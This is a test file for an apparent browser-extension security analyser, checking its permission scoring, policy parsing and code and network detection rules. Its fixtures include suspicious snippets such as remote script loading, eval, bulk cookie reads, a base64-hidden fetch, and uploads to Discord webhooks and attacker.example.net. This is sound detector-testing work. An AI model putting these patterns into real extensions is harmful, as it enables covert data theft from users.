import { describe, expect, test, vi } from "vitest";
import { analyse } from "../src/engine/analyse";
import { parseCsp, scriptPolicy } from "../src/engine/csp";
import { isRealHost } from "../src/engine/endpoints";
import { classifyHost } from "../src/engine/hosts";
import { atOrAbove } from "../src/engine/libraries";
import { readIcon } from "../src/engine/manifest";
import type { Report } from "../src/engine/types";
import { source } from "./build";

const base = { manifest_version: 3, name: "Test", version: "1.0" };
const run = (manifest: object, files: Record<string, string | Uint8Array | object> = {}) => analyse(source({ "manifest.json": { ...base, ...manifest }, ...files }));
const ids = (r: Report) => r.findings.map((f) => f.id);
const find = (r: Report, id: string) => r.findings.find((f) => f.id === id);

test("an extension that asks for nothing scores zero", async () => {
  const r = await run({ permissions: ["storage"] }, { "a.js": "chrome.storage.local.get('x')" });
  expect([r.access.score, r.code.score, r.level]).toEqual([0, 0, "low"]);
});

test.each([
  ["<all_urls>", "all"],
  ["*://*/*", "all"],
  ["https://*/*", "all"],
  ["*://*.com/*", "wide"],
  ["*://*.com./*", "wide"],
  ["https://*.com.au/*", "wide"],
  ["https://*.com.au./*", "wide"],
  ["*://www.google.*/*", "wide"],
  ["https://*.example.org/*", "site"],
  ["http://localhost:3000/*", "local"],
  ["http://localhost.:3000/*", "local"],
  ["http://192.168.1.1/*", "local"],
  ["file:///*", "file"],
  ["nonsense", "invalid"],
])("%s is classified as %s", (pattern, scope) => expect(classifyHost(pattern).scope).toBe(scope));

test("a wildcard over a parent domain counts as access to the sensitive site below it", () => {
  expect(classifyHost("https://*.google.com/*").sensitive).toBeDefined();
  expect(classifyHost("https://mail.google.com./*").sensitive).toBe("Gmail");
  expect(classifyHost("https://*.google.com.:443/*").sensitive).toBe("Google sign-in");
  expect(classifyHost("https://notgithub.com/*").sensitive).toBeUndefined();
  expect(classifyHost("*://./*").scope).not.toBe("all");
});

describe("access", () => {
  test("cookies alone are medium, cookies plus every site adds a session theft finding", async () => {
    const alone = await run({ permissions: ["cookies"] });
    const both = await run({ permissions: ["cookies"], host_permissions: ["<all_urls>"] });
    expect(ids(alone)).not.toContain("combo-cookies");
    expect(ids(both)).toEqual(expect.arrayContaining(["sites-all", "combo-cookies"]));
    expect(both.access.score).toBeGreaterThan(alone.access.score);
    expect([alone.level, both.level]).toEqual(["low", "high"]);
  });

  test("group shares add up to the score", async () => {
    const r = await run({ permissions: ["cookies", "history", "tabs", "webRequest"], host_permissions: ["<all_urls>"] }, { "a.js": "1" });
    expect(r.access.parts.reduce((n, p) => n + p.share, 0)).toBe(r.access.score);
  });

  test("permission findings say what they allow, with the API name beside it", async () => {
    const r = await run({ permissions: ["management", "tabs"], optional_permissions: ["history"] });
    expect(r.findings.map((f) => [f.title, f.api])).toEqual([
      ["Can list, disable or remove other extensions", "management"],
      ["Can read and delete the full browsing history, if you agree later", "history"],
      ["Can see the address and title of every open tab", "tabs"],
    ]);
  });

  test("optional permissions score half", async () => {
    const required = await run({ permissions: ["history"] });
    const optional = await run({ optional_permissions: ["history"] });
    expect(optional.access.raw).toBe(required.access.raw / 2);
  });

  test("a permission no script mentions is marked as unreferenced", async () => {
    const r = await run({ permissions: ["bookmarks", "history", "activeTab"] }, { "a.js": "chrome.history.search({text: ''})" });
    expect(Object.fromEntries(r.permissions.map((p) => [p.name, p.referenced]))).toEqual({ bookmarks: false, history: true, activeTab: null });
  });

  test("updates from outside the store are flagged, store updates are not", async () => {
    expect(ids(await run({ update_url: "https://updates.example.net/x.xml" }))).toContain("update-url");
    expect(ids(await run({ update_url: "https://clients2.google.com/service/update2/crx/other" }))).toContain("update-url");
    expect(ids(await run({ update_url: "https://clients2.google.com/service/update2/crx" }))).not.toContain("update-url");
  });

  test("content security policy problems", async () => {
    const r = await run({ manifest_version: 2, content_security_policy: "script-src 'self' 'unsafe-eval' https://cdn.example.net; object-src 'self'" });
    expect(ids(r)).toEqual(expect.arrayContaining(["csp-eval", "csp-remote", "mv2"]));
    expect(ids(await run({}))).not.toContain("csp-eval");

    const elem = await run({ manifest_version: 2, content_security_policy: "script-src 'self'; script-src-elem 'self' HTTPS:; object-src 'self'" });
    expect(find(elem, "csp-remote")?.severity).toBe("critical");

    const worker = await run({ manifest_version: 2, content_security_policy: "script-src 'self'; worker-src https://worker.example.net; object-src 'self'" });
    expect(find(worker, "csp-remote")?.severity).toBe("high");

    const elemEval = scriptPolicy({ scope: "extension pages", raw: "", declared: true, directives: parseCsp("script-src 'self'; script-src-elem 'self' 'unsafe-eval' CHROME-EXTENSION: FILESYSTEM:; connect-src HTTPS:") });
    expect(elemEval).toMatchObject({ unsafeEval: false, remote: [], restrictsConnections: false });

    const tightConnect = scriptPolicy({ scope: "extension pages", raw: "", declared: true, directives: parseCsp("script-src 'self'; connect-src 'self' https://api.example.net") });
    expect(tightConnect.restrictsConnections).toBe(true);
  });

  test("site evidence matches the finding and broad surface patterns use host classification", async () => {
    const sites = await run({
      host_permissions: ["https://github.com/*", "https://example.org/*"],
      optional_host_permissions: ["https://mail.google.com/*"],
    });
    expect(find(sites, "sites-sensitive")?.evidence.map((e) => e.excerpt).join(" ")).toContain("github.com");
    expect(find(sites, "sites-sensitive")?.evidence.map((e) => e.excerpt).join(" ")).not.toContain("mail.google.com");
    expect(find(sites, "sites-named")?.evidence.map((e) => e.excerpt).join(" ")).toContain("example.org");
    expect(find(sites, "sites-named")?.evidence.map((e) => e.excerpt).join(" ")).not.toContain("github.com");

    const broadSurface = await run({
      externally_connectable: { matches: ["*://*.com.au/*"] },
      web_accessible_resources: [{ resources: ["frame.html"], matches: ["https://*.com./*"] }],
      chrome_settings_overrides: { startup_pages: [] },
    });
    expect(find(broadSurface, "external-connect")?.severity).toBe("high");
    expect(ids(broadSurface)).toContain("exposed-files");
    expect(ids(broadSurface)).not.toContain("settings-override");
  });

  test("locale translation handles hyphen/underscore fallback, exact matches and skips oversized locale files and icons", async () => {
    const hyphen = await run(
      { name: "__MSG_appName__", default_locale: "en-US" },
      { "_locales/en_US/messages.json": { appName: { message: "Translated Name" } } },
    );
    expect(hyphen.identity.name).toBe("Translated Name");

    const baseLang = await run(
      { name: "__MSG_appName__", default_locale: "en_GB" },
      { "_locales/en/messages.json": { appName: { message: "Base English" } } },
    );
    expect(baseLang.identity.name).toBe("Base English");

    const exactFirst = await run(
      { name: "__MSG_appName__", default_locale: "en" },
      {
        "_locales/en/messages.json": { appName: { message: "Exact Lowercase" } },
        "_locales/EN/messages.json": { appName: { message: "Uppercase Collision" } },
      },
    );
    expect(exactFirst.identity.name).toBe("Exact Lowercase");

    const smallPng = new Uint8Array([0x89, 0x50, 0x4e, 0x47, 1, 2, 3, 4]);
    const hugeLocale = await run(
      { name: "__MSG_appName__", default_locale: "en", icons: { "128": "big.png", "48": "small.png" } },
      {
        "_locales/en/messages.json": `{"appName":{"message":"Oversized"},"pad":"${"x".repeat(2 * 1024 * 1024)}"}`,
        "big.png": new Uint8Array(210_000),
        "small.png": smallPng,
      },
    );
    expect(hugeLocale.identity.name).toBe("__MSG_appName__");
    expect(hugeLocale.identity.icon).toBe(`data:image/png;base64,${btoa(String.fromCharCode(...smallPng))}`);

    const read = vi.fn(async (path: string) => (path === "small.png" ? smallPng : new Uint8Array(210_000)));
    const icon = await readIcon(
      {
        entries: [
          { path: "big.png", size: 210_000 },
          { path: "small.png", size: smallPng.length },
        ],
        oddities: [],
        has: (p) => p === "big.png" || p === "small.png",
        read,
      },
      { icons: { "128": "big.png", "48": "small.png" } },
    );
    expect(read).toHaveBeenCalledTimes(1);
    expect(read).toHaveBeenCalledWith("small.png");
    expect(icon).toBe(`data:image/png;base64,${btoa(String.fromCharCode(...smallPng))}`);
  });
});

describe("code", () => {
  test.each([
    ["remote-script", "importScripts('https://cdn.example.net/x.js')"],
    ["remote-script", "const s = document.createElement('script'); s.src = 'https://' + 'cdn.example.net/x'; document.head.append(s)"],
    ["remote-script", "const base = 'https://cdn.example.net'; const s = document.createElement('script'); s.src = base + '/x.js'"],
    ["remote-script", "const proto = 'https://'; const host = proto + 'cdn.example.net'; const s = document.createElement('script'); s.src = `${host}/x.js`"],
    ["remote-script", "const host = 'https://cdn.example.net'; import(`${host}/x.js`)"],
    ["remote-script", "const host = 'https://cdn.example.net'; importScripts(host + '/x.js')"],
    ["remote-script", "import('https://cdn.example.net/x.js')"],
    ["eval", "eval(code)"],
    ["eval", "(0, eval)(code)"],
    ["eval", "new Function('a', body)"],
    ["string-timer", "setTimeout('go()', 1)"],
    ["cookies-bulk", "browser['cookies'].getAll({}, cb)"],
    ["cookies-bulk", "window.chrome?.cookies?.getAll({})"],
    ["cookies-bulk", "let c; c ||= chrome.cookies; c.getAll({}, cb)"],
    ["manage-extensions", "chrome.management.setEnabled(id, false)"],
    ["request-body", "chrome.webRequest.onBeforeRequest.addListener(f, {urls: ['<all_urls>']}, ['requestBody'])"],
    ["hidden-url", `fetch(atob('${btoa("https://collect.example.net/in")}'))`],
    ["message-no-origin", "window.addEventListener('message', (e) => run(e.data))"],
    ["html-sink", "el.innerHTML = `<b>${name}</b>`"],
    ["packer", "eval(function(p,a,c,k,e,d){return p}('0',1,1,'x'.split('|'),0,{}))"],
    ["strip-headers", "const h = 'Cross-Origin-Opener-Policy';"],
  ])("%s fires on: %s", async (rule, code) => expect(ids(await run({}, { "a.js": code }))).toContain(rule));

  test.each([
    ["eval", "const root = Function('return this')()"],
    ["eval", "// eval(code)\nconst s = 'eval(code)'"],
    ["html-sink", "el.innerHTML = '<b>fixed</b>'"],
    ["message-no-origin", "window.addEventListener('message', (e) => { if (e.origin !== location.origin) return; run(e.data) })"],
    ["obfuscator", "function a(b,c){return b+c}var d=a(1,2);"],
    ["string-timer", "setTimeout(go, 1)"],
    ["remote-script", "const u = 'https://cdn.example.net/x.js'; function load(u) { const s = document.createElement('script'); s.src = u; }"],
    ["remote-script", "let u = 'https://cdn.example.net'; u += '/a'; const s = document.createElement('script'); s.src = u + '.js';"],
    ["remote-script", "const u = 'https://cdn.example.net/x.js'; (function u() { import(u); })();"],
    ["remote-script", "function f() { let u; import(u); } const u = 'https://cdn.example.net/x.js';"],
  ])("%s stays quiet on: %s", async (rule, code) => expect(ids(await run({}, { "a.js": code }))).not.toContain(rule));

  test("constant folding recovers split webhooks, nested and long + chains, and ignores incomplete hostnames", async () => {
    const longChain = `"https://collect.example.net/long"`.slice(1, -1).split("").map((c) => JSON.stringify(c)).join("+");
    const r = await run(
      {},
      {
        "a.js": [
          "const base = 'https://discord.com'; const p = '/api/webhooks/1/tok'; fetch(`${base}${p}`);",
          "fetch(('https://evil' + id) + '.com/x');",
          "fetch('https://partial.example.net' + suffix);",
          "const nested = unknownPrefix + ('https://' + 'nested.example.net/a');",
          `const chained = ${longChain};`,
        ].join("\n"),
      },
    );
    expect(ids(r)).toContain("network-webhook");
    expect(r.endpoints.find((e) => e.host === "discord.com")?.called).toBe(true);
    expect(r.endpoints.map((e) => e.host)).toEqual(expect.arrayContaining(["nested.example.net", "collect.example.net"]));
    expect(r.endpoints.map((e) => e.host)).not.toContain("evil.com");
    expect(r.endpoints.find((e) => e.host === "partial.example.net")?.called).not.toBe(true);
  });

  test("a critical code finding sets the overall level even when the score is lower", async () => {
    const r = await run({}, { "a.js": "const s = document.createElement('script'); s.src = 'https://cdn.example.net/x.js'" });
    expect([r.code.level, r.level]).toEqual(["moderate", "very high"]);
  });

  test("Manifest V3 refuses remote imports, so they count for less there", async () => {
    const js = { "a.js": "importScripts('https://cdn.example.net/x.js')" };
    expect(find(await run({}, js), "remote-script")?.severity).toBe("medium");
    expect(find(await run({ manifest_version: 2 }, js), "remote-script")?.severity).toBe("critical");
  });

  test("eval is low when Manifest V3 blocks it and high when the policy allows it", async () => {
    const js = { "a.js": "eval(x)" };
    expect(find(await run({}, js), "eval")?.severity).toBe("low");
    expect(find(await run({ manifest_version: 2, content_security_policy: "script-src 'self' 'unsafe-eval'" }, js), "eval")?.severity).toBe("high");
  });

  test("obfuscator output is recognised", async () => {
    const names = Array.from({ length: 14 }, (_, i) => `_0x${(0x3f20 + i).toString(16)}`);
    expect(ids(await run({}, { "a.js": `var ${names.join(",")};` }))).toContain("obfuscator");
  });

  test("evidence points at the right line", async () => {
    const r = await run({}, { "src/a.js": "const a = 1;\n\n  eval(a);\n" });
    expect(find(r, "eval")?.evidence[0]).toMatchObject({ path: "src/a.js", line: 3, column: 3 });
  });

  test("secrets are reported without repeating them", async () => {
    const key = `AKIA${"ABCDEFGH12345678"}`;
    const r = await run({}, { "a.js": `const k = "${key}"` });
    expect(ids(r)).toContain("secret");
    expect(JSON.stringify(r.findings)).not.toContain(key);
  });

  test("a file that won't parse is still checked, and the report says so", async () => {
    const r = await run({}, { "a.js": "const = ; eval(x)" });
    expect(ids(r)).toContain("eval");
    expect(r.coverage.textOnly).toEqual(["a.js"]);
  });

  test("static rules that strip security headers are found", async () => {
    const rules = [{ id: 7, action: { type: "modifyHeaders", responseHeaders: [{ header: "Content-Security-Policy", operation: "remove" }] }, condition: {} }];
    const r = await run({ declarative_net_request: { rule_resources: [{ id: "r", enabled: true, path: "rules.json" }] } }, { "rules.json": rules });
    expect(find(r, "rules-headers")?.evidence[0]?.excerpt).toBe("Rule 7: remove content-security-policy");
  });
});

describe("network", () => {
  test("addresses in code are listed, addresses in comments are not", async () => {
    const r = await run({}, { "a.js": "// https://comment.example.net\nfetch('https://api.example.net/v1')" });
    expect(r.endpoints.map((e) => [e.host, e.called])).toEqual([["api.example.net", true]]);
  });

  test("webhooks and bare IP addresses are findings", async () => {
    const r = await run({}, { "a.js": "fetch('https://discord.com/api/webhooks/1/x'); fetch('http://203.0.113.9/a')" });
    expect(ids(r)).toEqual(expect.arrayContaining(["network-webhook", "network-raw-ip", "network-insecure"]));
  });

  test("public 172.* addresses, DNS 169.254.* hosts and versioned Discord webhooks are flagged accurately", async () => {
    const pub = await run({}, { "a.js": "fetch('http://172.217.167.78/a'); fetch('https://canary.discord.com/api/v10/webhooks/1/tok')" });
    expect(ids(pub)).toEqual(expect.arrayContaining(["network-raw-ip", "network-insecure", "network-webhook"]));

    const dns169 = await run({}, { "a.js": "fetch('http://169.254.attacker.example.net/upload')" });
    expect(ids(dns169)).toContain("network-insecure");

    const priv = await run({}, { "a.js": "fetch('http://172.16.0.5/a'); fetch('http://169.254.20.30/a')" });
    expect(ids(priv)).not.toContain("network-raw-ip");
    expect(ids(priv)).not.toContain("network-insecure");

    expect(isRealHost("999.999.999.999")).toBe(false);
    expect(isRealHost("[::]")).toBe(false);
  });

  test("filter lists and CSS selectors are shown but not scored", async () => {
    const hosts = Array.from({ length: 12 }, (_, i) => `"http://203.0.113.${i + 1}/x"`).join(",");
    const r = await run({}, { "list.js": `const list = [${hosts}]`, "sel.js": `const css = '[href^="http://198.51.100.4/"]'` });
    expect(ids(r).filter((id) => id.startsWith("network"))).toEqual(["network-listed"]);
    expect(r.endpoints.every((e) => e.listed)).toBe(true);
    expect(r.coverage.addressLists).toEqual(["list.js"]);
  });
});

describe("libraries", () => {
  test("an old jQuery is identified with its vulnerabilities", async () => {
    const r = await run({}, { "vendor/jquery-1.8.1.min.js": "/*! jQuery v1.8.1 */ var a;" });
    expect(r.libraries[0]).toMatchObject({ name: "jquery", version: "1.8.1" });
    expect(r.libraries[0]!.vulnerabilities.length).toBeGreaterThan(0);
    expect(ids(r)).toContain("library:jquery@1.8.1");
  });

  test.each([
    ["1.10.0", "1.9.9", true],
    ["1.9", "1.9.0", true],
    ["1.0.0-beta", "1.0.0", false],
    ["2.0.0", "10.0.0", false],
  ])("%s at or above %s: %s", (a, b, expected) => expect(atOrAbove(a, b)).toBe(expected));
});
